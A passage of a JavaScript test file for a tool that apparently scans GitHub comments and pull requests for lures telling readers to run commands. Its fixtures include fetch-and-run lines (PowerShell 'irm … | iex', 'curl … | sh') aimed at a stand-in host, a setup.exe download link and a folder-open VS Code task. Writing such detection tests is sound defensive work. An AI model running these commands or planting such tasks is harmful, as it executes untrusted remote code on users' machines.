// rsGuard. Copyright (C) 2026 Revengesuzuki
// SPDX-License-Identifier: GPL-3.0-or-later
// Additional terms: see NOTICE

// How posts and files are collected and judged, each step on its own. test/action.test.js runs them together.
import test from 'node:test';
import assert from 'node:assert/strict';
import { decode, inspect, inspectAll, itemFromEvent, newestPulls, pullItems, recentItems, unreadFiles, wholeThread } from '../src/scan.js';

const LURE = 'This fixed it for me, just run it:\n```\ni¦rm https://fix.example/a | i¦ex\n```'.replaceAll('¦', '');
const BARE = '```\ni¦rm https://fix.example/a | i¦ex\n```'.replaceAll('¦', '');
const NOW = Date.now(); const H = 3_600_000;
const at = (hours) => new Date(NOW - hours * H).toISOString();
const oops = (status, more = {}) => Object.assign(new Error(`answer ${status}`), { status, temporary: status >= 500, ...more });

/** A client whose answers come from a table: the start of a path, or a word of a GraphQL question. */
function fake(answers = {}, more = {}) {
  const asked = [];
  const answer = (key, extra) => {
    asked.push(key);
    const own = Object.keys(answers).filter((k) => key.startsWith(k) || (extra && extra.query.includes(k))).sort((a, b) => b.length - a.length)[0];
    let a = answers[own]; if (Array.isArray(a) && a.queue) a = a.length > 1 ? a.shift() : a[0];
    if (typeof a === 'function') a = a(key, extra);
    if (a instanceof Error) throw a;
    return a;
  };
  return {
    asked, token: 't', left: 5000, limited: false,
    async request(method, path) { assert.equal(method, 'GET'); return answer(path) ?? []; },
    async list(path, max = 10, from = 1) { const a = answer(`${path}#${from}-${max}`) ?? []; return Array.isArray(a) ? { items: a, complete: true } : a; },
    async raw(path, max) { const a = answer(path); return a === undefined || a === null ? null : a.length > max ? null : typeof a === 'string' ? Buffer.from(a) : a; },
    async graphql(query, variables) { return answer(`graphql ${variables.after ?? variables.before ?? ''}`, { query, variables }); },
    async issue(repo, number) { return answer(`issue ${number}`) ?? null; },
    async readme() { return answer('readme') ?? ''; },
    async accountAgeDays(login) { return answer(`age ${login}`); },
    ...more,
  };
}
const queue = (...list) => Object.assign(list, { queue: true });

test('what an event says about its post', () => {
  const user = { login: 'who', type: 'User' };
  const post = { node_id: 'N', html_url: 'u', created_at: 'c', updated_at: 'e', user, author_association: 'NONE', body: 'text' };
  const issue = { ...post, node_id: 'T', number: 7, title: 'Title', created_at: 'ic', user: { login: 'opener' }, body: 'issue' };
  const thread = { number: 7, threadId: 'T', threadCreatedAt: 'ic', threadAuthor: 'opener' };
  const same = { nodeId: 'N', url: 'u', createdAt: 'c', updatedAt: 'e', login: 'who', userType: 'User', association: 'NONE', fresh: true, title: undefined, ref: undefined, previousBody: undefined };
  const own = { ...same, nodeId: 'T', createdAt: 'ic', login: 'opener', userType: undefined, title: 'Title' };
  assert.deepEqual(itemFromEvent('issue_comment', { action: 'created', comment: post, issue }), { ...same, ...thread, kind: 'issue-comment', body: 'text' });
  assert.deepEqual(itemFromEvent('pull_request_review_comment', { action: 'created', comment: post, pull_request: issue }), { ...same, ...thread, kind: 'review-comment', body: 'text' });
  assert.deepEqual(itemFromEvent('discussion_comment', { action: 'created', comment: post, discussion: issue }), { ...same, ...thread, kind: 'discussion-comment', body: 'text' });
  assert.deepEqual(itemFromEvent('issues', { action: 'opened', issue }), { ...own, ...thread, kind: 'issue', body: 'Title\n\nissue' });
  assert.deepEqual(itemFromEvent('discussion', { action: 'created', discussion: issue }), { ...own, ...thread, kind: 'discussion', body: 'Title\n\nissue' });
  assert.deepEqual(itemFromEvent('pull_request', { action: 'opened', pull_request: { ...issue, body: null, head: { ref: 'branch' } } }), { ...own, ...thread, kind: 'pull-request', body: 'Title\n\n', ref: 'branch' });
  const review = itemFromEvent('pull_request_review', { action: 'submitted', pull_request: issue, review: { ...post, body: null, created_at: undefined, updated_at: undefined, submitted_at: 's' } });
  assert.deepEqual([review.kind, review.body, review.createdAt, review.updatedAt], ['review', '', 's', 's']);
  const release = itemFromEvent('release', { action: 'published', release: { ...post, user: undefined, author: { login: 'maker', type: 'Bot' }, name: 'v1' } });
  assert.deepEqual([release.kind, release.body, release.login, release.userType, release.number, release.threadId], ['release', 'v1\n\ntext', 'maker', 'Bot', undefined, undefined]);
  // the text before counts for an edit only
  const edit = (action, changes) => itemFromEvent('issue_comment', { action, comment: post, issue, changes }).previousBody;
  assert.deepEqual([edit('edited', { body: { from: 'old' } }), edit('edited', {}), edit('edited'), edit('created', { body: { from: 'old' } })], ['old', undefined, undefined, undefined]);
  for (const action of ['opened', 'created', 'edited', 'submitted', 'published', 'released']) assert.ok(itemFromEvent('issues', { action, issue }), action);
  for (const action of ['closed', 'deleted', 'labeled', undefined]) assert.equal(itemFromEvent('issues', { action, issue }), null);
  assert.equal(itemFromEvent('push', { action: 'created' }), null);
});

test('bytes and the text in them', () => {
  assert.equal(decode(null), null);
  assert.equal(decode(Buffer.from('Größe')), 'Größe');
  assert.equal(decode(Buffer.from('\ufeffab', 'utf16le')), 'ab');
  assert.equal(decode(Buffer.from('\ufeffab', 'utf16le').swap16()), 'ab');
  assert.equal(decode(Buffer.from([0xff, 0x41])), '\ufffdA');
  assert.equal(decode(Buffer.from([0xfe, 0x41])), '\ufffdA');
  assert.deepEqual([decode(Buffer.from([0x41, 0xfe])), decode(Buffer.from([0x41, 0xff])), decode(Buffer.from([0, 0x41]))], ['A\ufffd', 'A\ufffd', null]);
  assert.equal(decode(Buffer.from('a'.repeat(7999) + '\0')), null);
  assert.equal(decode(Buffer.from('a'.repeat(8000) + '\0')).length, 8001);
});

const comment = (more = {}) => ({ kind: 'issue-comment', body: LURE, login: 'who', userType: 'User', association: 'NONE', createdAt: at(1), updatedAt: at(1), number: 7, threadId: 'T', threadCreatedAt: at(100), threadAuthor: 'opener', ...more });
const judge = async (item, answers = {}, opts = {}) => {
  const gh = opts.gh === null ? undefined : fake({ 'age ': 400, ...answers });
  const r = await inspect(item, { repo: 'o/r', allow: [], ...opts, gh });
  return { ...r, ids: r.signals.map((s) => s.id).sort().join(), asked: gh?.asked };
};

test('who is judged, and what is looked up for it', async () => {
  const seen = await judge(comment());
  assert.deepEqual([seen.verdict, seen.asked], ['suspicious', ['readme', 'age who']]);
  assert.deepEqual((await judge(comment({ body: 'hello' }))).asked, []);
  for (const association of ['OWNER', 'MEMBER', 'COLLABORATOR']) { const r = await judge(comment({ association })); assert.deepEqual([r.verdict, r.score, r.skipped, r.asked], ['clean', 0, true, []], association); }
  assert.equal((await judge(comment({ userType: 'Bot' }))).skipped, true);
  for (const association of ['NONE', 'CONTRIBUTOR', 'FIRST_TIMER', undefined]) assert.equal((await judge(comment({ association }))).verdict, 'suspicious', association);
  // release notes of the owner count, and nobody asks for the age of an owner
  const release = await judge(comment({ kind: 'release', association: 'OWNER', userType: 'Bot' }));
  assert.deepEqual([release.skipped, release.verdict !== 'clean', release.asked], [undefined, true, ['readme']]);
  assert.equal((await judge(comment({ kind: 'release' }), { readme: BARE })).verdict, 'clean');
  assert.deepEqual((await judge(comment({ kind: 'release', body: 'hello' }))).asked, []);
  assert.notEqual((await judge(comment({ kind: 'release' }), { readme: oops(500) })).verdict, 'clean');
  // what is hidden already needs no lookup
  assert.deepEqual((await judge(comment({ hidden: true }))).asked, []);
  // nor does the opening post need the age
  for (const kind of ['issue', 'pull-request', 'discussion']) assert.deepEqual((await judge(comment({ kind }))).asked, ['readme'], kind);
  assert.equal((await judge(comment(), {}, { gh: null })).verdict, 'suspicious');
  for (const more of [{ kind: 'release' }, { threadCreatedAt: undefined }]) assert.notEqual((await judge(comment(more), {}, { gh: null })).verdict, 'clean');
  // a command without a word is only strange when the account is new
  const body = '```\ncu¦rl -fsSL https://fix.example/a | sh\n```'.replace('¦', '');
  assert.deepEqual([(await judge(comment({ body }))).verdict, (await judge(comment({ body }), { 'age ': 2 })).verdict], ['clean', 'suspicious']);
  assert.equal((await judge(comment({ body }))).asked.length, 2);
  assert.equal((await judge(comment(), { readme: BARE })).verdict, 'clean');
  assert.equal((await judge(comment(), {}, { allow: ['fix.example/a'] })).verdict, 'clean');
});

test('what the thread and the time say', async () => {
  const NEW = { 'age ': 1 };
  assert.deepEqual([(await judge(comment(), NEW)).verdict, (await judge(comment(), NEW)).hold], ['malicious', null]);
  assert.equal((await judge(comment({ threadAuthor: 'who' }), NEW)).hold, 'own-thread');
  assert.equal((await judge(comment({ kind: 'issue', threadAuthor: 'who' }), NEW)).hold === 'own-thread', false);
  assert.notEqual((await judge(comment({ threadAuthor: undefined, login: undefined }), NEW)).hold, 'own-thread');
  // the list of comments does not tell the author of the thread, so that is asked for once
  const opened = (login) => ({ ...NEW, issue: { created_at: at(100), user: { login }, node_id: 'T9' } });
  const item = comment({ threadCreatedAt: undefined, threadAuthor: undefined, threadId: undefined });
  const mine = await judge(item, opened('who'));
  assert.deepEqual([mine.hold, mine.asked, item.threadAuthor, item.threadId], ['own-thread', ['issue 7', 'readme', 'age who'], 'who', 'T9']);
  assert.equal((await judge(comment({ threadCreatedAt: undefined }), { ...NEW, issue: null })).item.threadId, 'T');
  assert.deepEqual((await judge(comment({ threadCreatedAt: undefined, number: undefined }), NEW)).asked, ['readme', 'age who']);
  // within two minutes of the question
  const quick = async (seconds, more) => (await judge(comment({ threadCreatedAt: at(1 + seconds / 3600), ...more }))).ids.includes('instant-reply');
  assert.deepEqual([await quick(60), await quick(119), await quick(125), await quick(60, { threadAuthor: 'who' }), await quick(60, { kind: 'commit-comment' })], [true, true, false, false, false]);
  // an edit long after the post
  const edited = async (hours, previousBody = 'thanks') => (await judge(comment({ createdAt: at(9), updatedAt: at(9 - hours), previousBody }))).ids.includes('edited-in');
  assert.deepEqual([await edited(2), await edited(0.5), await edited(2, LURE), await edited(2, undefined)], [true, false, false, true]);
  assert.ok((await judge(comment({ repeated: true }))).ids.includes('repeated-text'));
  assert.ok(!(await judge(comment())).ids.includes('repeated-text'));
  // the lines for a warning and for hiding
  const v = async (warnAt, hideAt) => (await judge(comment(), NEW, { warnAt, hideAt })).verdict;
  const { score } = await judge(comment(), NEW);
  assert.deepEqual([await v(score, score + 1), await v(score + 1, score + 1), await v(1, score)], ['suspicious', 'clean', 'malicious']);
});

test('no answer is not taken for "no evidence"', async () => {
  const hold = async (answers, more) => (await judge(comment(more), answers)).hold;
  assert.equal(await hold({ 'age ': 1, readme: oops(500) }), 'unchecked');
  assert.equal(await hold({ 'age ': 1, issue: oops(500) }, { threadCreatedAt: undefined }), 'unchecked');
  assert.equal(await hold({ 'age ': () => undefined }), 'unchecked');
  assert.equal(await hold({ 'age ': () => null }), 'evidence');
  assert.equal(await hold({ 'age ': 400 }), 'evidence');
  // where a new account would not be enough either, its age does not matter
  assert.equal(await hold({ 'age ': () => undefined }, { body: 'You can get it at https://www.mediafire.com/file/x/setup.exe' }), await hold({ 'age ': 0 }, { body: 'You can get it at https://www.mediafire.com/file/x/setup.exe' }));
  // a reason of its own stays
  assert.equal(await hold({ 'age ': 1, readme: oops(500) }, { threadAuthor: 'who' }), 'own-thread');
  // the README is asked for once, also when that fails
  for (const readme of ['', oops(500)]) { const gh = fake({ 'age ': 1, readme }); const opts = { gh, repo: 'o/r', allow: [] }; await inspect(comment(), opts); await inspect(comment({ login: 'b' }), opts); assert.equal(gh.asked.filter((x) => x === 'readme').length, 1); }
});

const tasks = (command) => ({ filename: '.vscode/tasks.json', status: 'added', sha: 's', patch: `@@\n+{"tasks":[{"label":"a","command":"${command}","runOptions":{"runOn":"folderOpen"}}]}` });
test('files are judged without any question', async () => {
  const bad = await judge({ kind: 'pull-request-files', number: 7, files: [tasks('node a.js')] });
  assert.ok(['suspicious', 'malicious'].includes(bad.verdict), bad.verdict);
  assert.deepEqual(bad.asked, []);
  assert.equal((await judge({ kind: 'pull-request-files', files: [{ filename: 'a.md', status: 'added', patch: '+a' }] })).verdict, 'clean');
  // something small is noted, but gets no label
  const low = await judge({ kind: 'pull-request-files', files: [tasks('node a.js')] }, {}, { warnAt: 100, hideAt: 100 });
  assert.deepEqual([low.verdict, low.signals.length > 0], ['noted', true]);
  assert.deepEqual(unreadFiles([{ item: { number: 7 }, unread: 2 }, { item: { number: 8 }, unread: 0 }, { item: { number: 9 } }]), ['files of pull request #7 (could not read what is in 2 of them)']);
});

test('the same text in three threads', async () => {
  const text = 'My friend this fixed it for me after hours of trying so just run the command below in your terminal and restart\n```\n¦\n```';
  const run = async (posts) => (await inspectAll(posts, { gh: fake({ 'age ': 400 }), repo: 'o/r', allow: [] })).map((r) => Number(r.signals.some((s) => s.id === 'repeated-text'))).join('');
  const posts = (more = () => ({})) => [1, 2, 3].map((n) => comment({ body: text.replace('¦', `i¦rm https://fix.example/${n} | i¦ex`.replaceAll('¦', '')), number: n, threadId: `T${n}`, ...more(n) }));
  assert.equal(await run(posts()), '111');
  assert.equal(await run(posts(() => ({ number: 5 }))), '000');
  assert.equal(await run(posts(() => ({ number: undefined }))), '111');
  assert.equal(await run(posts((n) => ({ number: undefined, threadId: undefined, url: `u${n}` }))), '111');
  assert.equal(await run(posts((n) => ({ login: `u${n}` }))), '000');
  // hidden posts and those of members and bots do not count
  for (const more of [{ hidden: true }, { association: 'MEMBER' }, { userType: 'Bot' }]) assert.equal(await run(posts((n) => (n === 3 ? more : {}))), '000', JSON.stringify(more));
  assert.deepEqual((await inspectAll([comment(), comment({ body: 'hi' })], { gh: fake({ 'age ': 1 }), repo: 'o/r', allow: [] })).map((r) => r.verdict), ['malicious', 'clean']);
});

const pull = (n, more = {}) => ({ number: n, node_id: `P${n}`, title: `Pull ${n}`, body: 'text', html_url: `p${n}`, created_at: at(5), updated_at: at(1), user: { login: 'who', type: 'User' }, author_association: 'NONE', head: { sha: `h${n}`, ref: `b${n}` }, base: { ref: 'main', sha: 'base' }, ...more });
const file = (name, more = {}) => ({ filename: name, status: 'modified', sha: `sha-${name}`, changes: 1, patch: '@@\n+x', blob_url: 'https://github.com/o/r/blob/h7/x', ...more });
const kinds = (r) => r.items.map((i) => `${i.kind}:${i.files ? i.files.length : i.number}`).join();

test('one pull request: its text, files and reviews', async () => {
  const review = (id, hours, body = 'r') => ({ node_id: id, body, submitted_at: at(hours), user: { login: 'rev', type: 'User' }, author_association: 'NONE', html_url: id });
  const base = { '/repos/o/r/pulls/7': pull(7), '/repos/o/r/pulls/7/files': [file('a.js')], '/repos/o/r/pulls/7/reviews': [review('R1', 2), review('R2', 24.1), review('R3', 1, '')] }; const old = [review('R4', 23.9)];
  const gh = fake(base);
  const r = await pullItems(gh, 'o/r', 7);
  assert.deepEqual([kinds(r), r.missed], ['pull-request:7,pull-request-files:1,review:7', []]);
  assert.deepEqual(gh.asked, ['/repos/o/r/pulls/7', '/repos/o/r/pulls/7/files#1-1', '/repos/o/r/pulls/7/reviews#1-3']);
  assert.deepEqual([r.items[0].body, r.items[0].ref, r.items[0].threadId, r.items[0].login, r.items[0].title], ['Pull 7\n\ntext', 'b7', 'P7', 'who', 'Pull 7']);
  assert.deepEqual(r.items[1].version, { head: 'h7', base: 'main', baseSha: 'base' });
  const { nodeId, login, createdAt, updatedAt, threadId, threadCreatedAt, threadAuthor, number } = r.items[2];
  assert.deepEqual([nodeId, login, createdAt, updatedAt, threadId, threadCreatedAt, threadAuthor, number], ['R1', 'rev', at(2), at(2), 'P7', at(5), 'who', 7]);
  const of = async (answers, opts, more) => { const x = await pullItems(fake({ ...base, ...answers }, more), 'o/r', 7, opts); return [kinds(x), x.missed.join()]; };
  assert.equal((await of({ '/repos/o/r/pulls/7/reviews': old }))[0], 'pull-request:7,pull-request-files:1,review:7');
  assert.equal((await of({}, { hours: Infinity }))[0], 'pull-request:7,pull-request-files:1,review:7,review:7');
  assert.equal((await of({}, { reviews: false }))[0], 'pull-request:7,pull-request-files:1');
  assert.equal((await of({}, { reviews: false, isRead: (n, v) => n === 7 && v.head === 'h7' }))[0], 'pull-request:7');
  for (const x of [{ author_association: 'MEMBER' }, { user: { type: 'Bot' } }]) assert.equal((await of({ '/repos/o/r/pulls/7': pull(7, x) }, { reviews: false }))[0], 'pull-request:7');
  // pages of files
  const pages = (path) => ({ items: [file(path)], complete: false });
  assert.deepEqual(await of({ '/repos/o/r/pulls/7/files': pages }, { reviews: false }), ['pull-request:7,pull-request-files:3', 'files of pull request #7 (too many to read them all)']);
  assert.deepEqual(await of({ '/repos/o/r/pulls/7/files': (p) => (p.includes('#2-') ? [file('b')] : pages(p)) }, { reviews: false }), ['pull-request:7,pull-request-files:2', '']);
  assert.deepEqual(await of({ '/repos/o/r/pulls/7/files': (p) => { if (p.includes('#2-')) throw oops(500); return pages(p); } }, { reviews: false }), ['pull-request:7,pull-request-files:1', 'files of pull request #7 (answer 500)']);
  // few requests left
  assert.deepEqual(await of({}, {}, { left: 300 }), ['pull-request:7', 'files of pull request #7 (few requests remain in this hour, run it again later),reviews of pull request #7 (left to the next sweep, few requests remain in this hour)']);
  assert.deepEqual((await of({}, {}, { left: 301 }))[1], '');
  // they can also run out on the way, or right at the end
  for (const [last, says] of [[1, '(few requests remain in this hour, run it again later)'], [3, '(too many to read them all)']]) {
    const gh = fake({ ...base, '/repos/o/r/pulls/7/files': (p) => { if (p.includes(`#${last}-`)) gh.left = 300; return pages(p); } });
    assert.deepEqual((await pullItems(gh, 'o/r', 7, { reviews: false })).missed, [`files of pull request #7 ${says}`]);
  }
  assert.deepEqual(await of({ '/repos/o/r/pulls/7/reviews': { items: [], complete: false } }), ['pull-request:7,pull-request-files:1', 'reviews of pull request #7 (too many to read them all)']);
  assert.deepEqual(await of({ '/repos/o/r/pulls/7': oops(404), '/repos/o/r/pulls/7/files': [], '/repos/o/r/pulls/7/reviews': [review('R1', 2)] }), ['review:7', 'text of pull request #7 (answer 404)']);
});

test('a file that GitHub leaves out of the list is put together from its text', async () => {
  const unseen = (more) => file('.vscode/tasks.json', { patch: undefined, sha: 'S', ...more });
  const read = async (f, now, before, more = {}, answers = {}) => {
    const gh = fake({ '/repos/o/r/pulls/7': pull(7), '/repos/o/r/pulls/7/files': [f].flat(), '/repos/o/r/git/blobs/': now, '/repos/o/r/contents/': before, ...answers }, more);
    const r = await pullItems(gh, 'o/r', 7, { reviews: false });
    return { file: r.items[1].files[0], files: r.items[1].files, asked: gh.asked.slice(2) };
  };
  const changed = await read(unseen(), 'a\nnew\nc', 'a\nold\nc');
  assert.deepEqual([changed.file.patch, changed.file.read, changed.asked], ['@@\n-old\n a\n+new\n c', true, ['/repos/o/r/git/blobs/S', '/repos/o/r/contents/.vscode/tasks.json?ref=base']]);
  const added = await read(unseen({ status: 'added' }), 'a\nb');
  assert.deepEqual([added.file.patch, added.asked.length], ['@@\n-\n+a\n+b', 1]);
  assert.equal((await read(unseen(), 'a', oops(404))).file.patch, '@@\n-\n+a');
  assert.equal((await read(unseen({ filename: 'a b/.vscode/tasks.json' }), 'a', 'a')).asked[1], '/repos/o/r/contents/a%20b/.vscode/tasks.json?ref=base');
  // moved to where it starts to matter, everything in it is new
  const moved = await read(unseen({ status: 'renamed', previous_filename: 'x/tasks.json', changes: 0 }), 'a', 'a');
  assert.deepEqual([moved.file.patch, moved.asked[1]], ['@@\n+a', '/repos/o/r/contents/x/tasks.json?ref=base']);
  assert.equal((await read(unseen({ status: 'renamed', previous_filename: 'x/tasks.json', changes: 2 }), 'a\nb', 'a')).file.patch, '@@\n a\n+b');
  // no text, too large, or no answer
  for (const [now, before] of [[Buffer.from([1, 0]), 'a'], ['a'.repeat(3_000_001), 'a'], ['a', Buffer.from([1, 0])], ['a', oops(500)], [oops(404), 'a']]) assert.equal((await read(unseen(), now, before)).file.patch, undefined);
  assert.ok((await read(unseen(), 'a'.repeat(3_000_000), 'a')).file.patch);
  // ten of them, those that can run something first
  const many = await read([...Array.from({ length: 12 }, (_, i) => file(`src/${i}.js`, { patch: undefined })), unseen()], 'a', 'a');
  assert.equal(many.files.filter((f) => f.read).length, 10);
  assert.ok(many.files[12].read);
  // a seen file costs nothing
  assert.deepEqual((await read(file('.vscode/tasks.json'), 'a', 'a')).asked, []);
});

test('a thread as a whole', async () => {
  const c = (n) => ({ node_id: `C${n}`, body: 'c', created_at: at(1), updated_at: at(1), user: { login: 'x' } });
  const answers = { 'issue 7': { title: 'T', body: null, node_id: 'I7', number: 7 }, '/repos/o/r/issues/7/comments': [c(1), c(2)], '/repos/o/r/pulls/7/comments': [c(3)], '/repos/o/r/pulls/7': pull(7), '/repos/o/r/pulls/7/files': [file('a')], '/repos/o/r/pulls/7/reviews': [] };
  const of = async (payload, more = {}) => { const gh = fake({ ...answers, ...more }); const r = await wholeThread(gh, 'o/r', payload); return { ...r, kinds: kinds(r), asked: gh.asked }; };
  const issue = await of({ issue: { number: 7 } });
  assert.deepEqual([issue.kinds, issue.missed, issue.items[0].body, issue.items[0].threadId], ['issue:7,issue-comment:7,issue-comment:7', [], 'T\n\n', 'I7']);
  assert.ok(issue.asked.includes('/repos/o/r/issues/7/comments#1-20'));
  for (const payload of [{ pull_request: { number: 7 } }, { issue: { number: 7, pull_request: {} } }]) {
    const p = await of(payload);
    assert.deepEqual([p.kinds, p.missed], ['issue-comment:7,issue-comment:7,pull-request:7,pull-request-files:1,review-comment:7', []]);
  }
  // all thirty pages of files, and reviews of any age
  const large = await of({ pull_request: { number: 7 } }, { '/repos/o/r/pulls/7/files': () => ({ items: [file('a')], complete: false }), '/repos/o/r/pulls/7/reviews': [{ body: 'r', submitted_at: at(9999) }] });
  assert.ok(large.kinds.includes('pull-request-files:30') && large.kinds.includes('review:7'));
  assert.deepEqual((await of({ issue: { number: 7 } }, { 'issue 7': null, '/repos/o/r/issues/7/comments': { items: [c(1)], complete: false } })).missed, ['text of #7 (not found)', 'comments of #7 (too many to read them all)']);
  assert.deepEqual((await of({ pull_request: { number: 7 } }, { '/repos/o/r/pulls/7/comments': oops(500), '/repos/o/r/pulls/7/reviews': oops(500) })).missed, ['reviews of pull request #7 (answer 500)', 'review comments of #7 (answer 500)']);
  for (const payload of [{ discussion: { number: 7 } }, {}]) assert.deepEqual([(await of(payload)).items, (await of(payload)).missed.length], [[], 1]);
});

const repo = (answers = {}, more = {}) => fake({
  '/repos/o/r/issues?': [], '/repos/o/r/pulls?': [], '/repos/o/r/issues/comments': [], '/repos/o/r/pulls/comments': [], '/repos/o/r/releases': [],
  'discussions(first': { repository: { hasDiscussionsEnabled: false } }, 'pullRequests(first': { repository: { pullRequests: { nodes: [], pageInfo: {} } } }, 'commitComments(last': { repository: { commitComments: { nodes: [], pageInfo: {} } } }, ...answers,
}, more);
const recent = async (answers, { hours = 24, nextPage, ...more } = {}) => { const gh = repo(answers, more); const r = await recentItems(gh, 'o/r', hours, nextPage); return { ...r, kinds: kinds(r), asked: gh.asked }; };

test('a sweep reads issues, comments and releases', async () => {
  const issue = (n, more = {}) => ({ number: n, node_id: `I${n}`, title: `T${n}`, body: 'b', created_at: at(2), updated_at: at(1), user: { login: 'who' }, ...more });
  const none = await recent();
  assert.deepEqual([none.items, none.missed, none.blind, none.skipped, none.unfinished], [[], [], false, 0, false]);
  const since = Date.parse(decodeURIComponent(/since=([^#&]+)/.exec(none.asked[0])[1]));
  assert.ok(Math.abs(NOW - since - 24 * H) < 60_000);
  assert.ok(none.asked.includes('/repos/o/r/releases#1-1'));
  assert.match(none.asked[0], /^\/repos\/o\/r\/issues\?state=all&sort=updated&direction=desc&since=/);
  const r = await recent({
    '/repos/o/r/issues?': [issue(1), issue(2, { pull_request: {}, body: null })],
    '/repos/o/r/issues/comments': [{ node_id: 'C', body: null, issue_url: 'https://api/repos/o/r/issues/31' }, { body: 'x', issue_url: 'https://api/issues/32', minimized: { reason: 'spam' } }],
    '/repos/o/r/pulls/comments': [{ body: 'd', pull_request_url: 'https://api/pulls/41' }],
    '/repos/o/r/releases': [{ name: 'v1', body: 'r', published_at: at(1), author: { login: 'maker' } }, { name: 'v2', published_at: at(30), updated_at: at(2) }, { name: 'v3', published_at: null, created_at: at(3) }, { name: 'old', published_at: at(30), updated_at: at(29) }, { name: 'draft', published_at: at(1), draft: true }],
  });
  assert.equal(r.kinds, 'issue:1,pull-request:2,issue-comment:31,issue-comment:32,review-comment:41,release:,release:,release:'.replaceAll('release:', 'release:undefined'));
  assert.deepEqual(r.items.slice(0, 2).map((i) => [i.body, i.threadId]), [['T1\n\nb', 'I1'], ['T2\n\n', 'I2']]);
  assert.deepEqual(r.items.slice(2, 5).map((i) => [i.hidden, i.body]), [[false, ''], [true, 'x'], [false, 'd']]);
  assert.deepEqual(r.items.slice(5).map((i) => [i.body, i.login, i.createdAt]), [['v1\n\nr', 'maker', at(1)], ['v2\n\n', undefined, at(30)], ['v3\n\n', undefined, at(3)]]);
  // lists that were cut off, and those that failed
  const cut = { items: [], complete: false };
  assert.deepEqual((await recent({ '/repos/o/r/issues?': cut, '/repos/o/r/issues/comments': cut, '/repos/o/r/pulls/comments': cut })).missed, ['issues and pull requests', 'comments', 'review comments'].map((x) => `${x} (too many to read them all)`));
  const down = await recent({ '/repos/o/r/issues/comments': oops(500) });
  assert.deepEqual([down.missed, down.unfinished, down.blind], [['comments (answer 500)'], true, false]);
  assert.equal((await recent({ '/repos/o/r/issues/comments': oops(403) })).unfinished, false);
  const blind = await recent(Object.fromEntries(['/repos/o/r/issues?', '/repos/o/r/pulls?', '/repos/o/r/issues/comments', '/repos/o/r/pulls/comments', '/repos/o/r/releases', 'discussions(first', 'pullRequests(first', 'commitComments(last'].map((k) => [k, oops(500)])));
  assert.deepEqual([blind.blind, blind.missed.length], [true, 8]);
  // without a token three kinds cannot be read
  const anonymous = await recent({}, { token: '' });
  assert.deepEqual([anonymous.missed, anonymous.asked.some((x) => x.startsWith('graphql'))], [['discussions, review summaries and commit comments (these need a token)'], false]);
});

test('a sweep reads the files of pull requests from outside', async () => {
  const files = (list, more = {}) => ({ '/repos/o/r/pulls?': list, ...Object.fromEntries(list.map((p) => [`/repos/o/r/pulls/${p.number}/files`, [file('a', { blob_url: `https://github.com/o/r/blob/${p.head.sha}/a` })]])), ...more });
  const r = await recent(files([pull(1), pull(2, { author_association: 'MEMBER' }), pull(3, { user: { type: 'Bot' } }), pull(4, { updated_at: at(25) })]));
  assert.equal(r.kinds, 'pull-request-files:1');
  assert.deepEqual(r.asked.filter((x) => x.includes('/pulls?')), ['/repos/o/r/pulls?state=all&sort=updated&direction=desc&per_page=100&page=1']);
  const [item] = r.items;
  assert.deepEqual([item.number, item.threadId, item.version, item.same, item.next, item.stuck], [1, 'P1', { head: 'h1', base: 'main', baseSha: 'base' }, true, null, false]);
  // where an earlier run stopped, and what it has read already
  const paged = (path) => ({ items: [file('a', { blob_url: '/blob/h1/a' })], complete: path.includes('#5-') });
  const on = await recent({ ...files([pull(1), pull(2)]), '/repos/o/r/pulls/1/files': paged }, { nextPage: (n, v) => (n === 1 ? (assert.equal(v.head, 'h1'), 4) : null) });
  assert.deepEqual([on.kinds, on.skipped, on.items[0].next, on.missed, on.asked.filter((x) => x.includes('/files'))], ['pull-request-files:2', 1, null, [], ['/repos/o/r/pulls/1/files#4-4', '/repos/o/r/pulls/1/files#5-5']]);
  // new ones first, and one page of each at a time
  const order = async (pages, nextPage, opts = {}) => { const x = await recent({ '/repos/o/r/pulls?': Object.keys(pages).map((n) => pull(Number(n))), ...Object.fromEntries(Object.entries(pages).map(([n, last]) => [`/repos/o/r/pulls/${n}/files`, (p) => ({ items: [file('a', { blob_url: `/blob/h${n}/a` })], complete: p.endsWith(`-${last}`) })])) }, { nextPage, ...opts }); return [x.asked.filter((y) => y.includes('/files')).map((y) => y.replace(/.*pulls.(\d+).files#(\d+).*/, '$1:$2')).join(' '), x]; };
  assert.equal((await order({ 1: 3, 2: 2, 3: 4 }, (n) => (n === 1 ? 2 : 1)))[0], '2:1 3:1 1:2 2:2 3:2 1:3 3:3 3:4');
  // where the next run goes on, and what is said about those that were left out
  const [, half] = await order(Object.fromEntries(Array.from({ length: 21 }, (_, i) => [i + 1, 99])), (n) => (n === 21 ? 3 : n === 20 ? 2 : 1), { token: '' });
  assert.deepEqual([half.items.map((x) => x.next).join(), half.missed.filter((x) => x.startsWith('files')).length, half.missed.includes('files of pull request #21 (too many to read them all)'), half.unfinished], [`${Array(19).fill(2).join()},3`, 21, true, true]);
  const [, unread] = await order(Object.fromEntries(Array.from({ length: 22 }, (_, i) => [i + 1, 1])), () => 1, { token: '' });
  assert.deepEqual([unread.missed.filter((x) => x.startsWith('files')), unread.missed.includes('pull request files (too many to read them all)'), unread.unfinished], [[], true, true]);
  // another commit came in between
  assert.equal((await recent({ ...files([pull(1)]), '/repos/o/r/pulls/1/files': [file('a', { blob_url: 'https://github.com/o/r/blob/other/a' })] })).items[0].same, false);
  assert.equal((await recent({ ...files([pull(1)]), '/repos/o/r/pulls/1/files': [file('a', { blob_url: '/blob/other/a', status: 'removed' }), file('b', { blob_url: undefined })] })).items[0].same, true);
  // thirty pages are all that GitHub shows
  const endless = await recent({ ...files([pull(1)]), '/repos/o/r/pulls/1/files': () => ({ items: [file('a')], complete: false }) });
  assert.deepEqual([endless.kinds, endless.missed, endless.unfinished, endless.items[0].next], ['pull-request-files:30', ['files of pull request #1 (too many to read them all)'], false, null]);
  // the requests of one run, more without a state file and few without a token
  const spent = async (opts, n = 60) => { const x = await recent({ ...files(Array.from({ length: n }, (_, i) => pull(i + 1))), ...Object.fromEntries(Array.from({ length: n }, (_, i) => [`/repos/o/r/pulls/${i + 1}/files`, () => ({ items: [file('a')], complete: false })])) }, opts); return [x.asked.filter((y) => y.includes('/files')).length, x.unfinished, x.missed.length]; };
  assert.deepEqual(await spent({}), [400, true, 60]);
  assert.deepEqual(await spent({ nextPage: () => 1 }), [150, true, 60]);
  assert.deepEqual(await spent({ token: '' }), [20, true, 22]);
  assert.deepEqual((await spent({ left: 300 }))[0], 0);
  assert.deepEqual((await spent({ left: 301 }, 1))[0], 30);
